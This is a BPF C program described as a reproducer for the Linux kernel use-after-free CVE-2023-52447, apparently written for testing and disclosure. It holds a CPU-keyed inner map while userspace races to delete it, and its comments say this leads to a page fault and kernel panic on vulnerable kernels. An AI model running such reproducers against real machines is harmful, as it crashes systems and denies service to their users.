// SPDX-License-Identifier: GPL-2.0
//
// CVE-2023-52447 reproducer - BPF program
//
// Perf event program that fires at 997 Hz on each CPU. It looks up
// an inner array map from the outer hash-of-maps using the CPU id,
// then iterates over the inner map's entries to spend as much time
// as possible holding a reference to the inner map.
//
// On vulnerable kernels, if userspace deletes the inner map from
// the outer map while we're iterating, the inner map is freed
// (use-after-free) and we page fault in array_map_lookup_elem.

#include "vmlinux.h"
#include <bpf/bpf_helpers.h>

/*
 * Number of entries in each inner array map. Larger values mean more
 * time spent iterating, which widens the race window. Reduce this if
 * the BPF verifier rejects the program on older kernels.
 */
#define INNER_MAP_MAX_ENTRIES 7000000

struct inner_map_type {
  __uint(type, BPF_MAP_TYPE_ARRAY);
  __uint(max_entries, INNER_MAP_MAX_ENTRIES);
  __type(key, u32);
  __type(value, u64);
};

/*
 * Outer map: hash of maps, keyed by CPU id.
 * max_entries is resized at load time to the number of online CPUs.
 *
 * Userspace continuously inserts and deletes inner maps from this
 * outer map, racing with BPF programs that are iterating over the
 * inner maps.
 */
struct {
  __uint(type, BPF_MAP_TYPE_HASH_OF_MAPS);
  __uint(max_entries, 1024);
  __type(key, u32);
  __array(values, struct inner_map_type);
} outer_map SEC(".maps");

struct {
  __uint(type, BPF_MAP_TYPE_PROG_ARRAY);
  __uint(max_entries, 5);
  __type(key, u32);
  __type(value, u32);
} programs SEC(".maps");

SEC("perf_event")
int tail(struct bpf_perf_event_data *ctx) { return 0; }

SEC("perf_event")
int on_event(void *ctx) {
  u32 cpu = bpf_get_smp_processor_id();

  /* Look up the inner map for this CPU */
  void *inner_map = bpf_map_lookup_elem(&outer_map, &cpu);
  if (!inner_map) {
    bpf_printk("repro: nothing in inner map");
    return 0;
  }

  /*
   * Iterate over the entire inner map to keep the BPF program
   * busy holding a pointer to the inner map. Each call to
   * bpf_map_lookup_elem(inner_map, ...) dereferences the inner
   * map's memory.
   *
   * If userspace deletes this inner map from the outer map while
   * we're iterating, bpf_map_fd_put_ptr() is called, which on
   * vulnerable kernels frees the inner map without waiting for
   * all RCU grace periods. Our subsequent lookups then access
   * freed memory:
   *
   *   array_map_lookup_elem() -> page fault -> kernel panic
   */
  u64 sum = 0;
#pragma clang loop unroll(full)
  for (int i = 0; i < 1000; i++) {
    int j = i * 1000;
    u64 *val = bpf_map_lookup_elem(inner_map, &j);
    if (val) {
      *val = bpf_get_prandom_u32();
      sum += *val;
    }
  }

  bpf_tail_call(ctx, &programs, 0);
  bpf_printk("total sum so far %d", sum);
  return sum;
}

char LICENSE[] SEC("license") = "GPL";
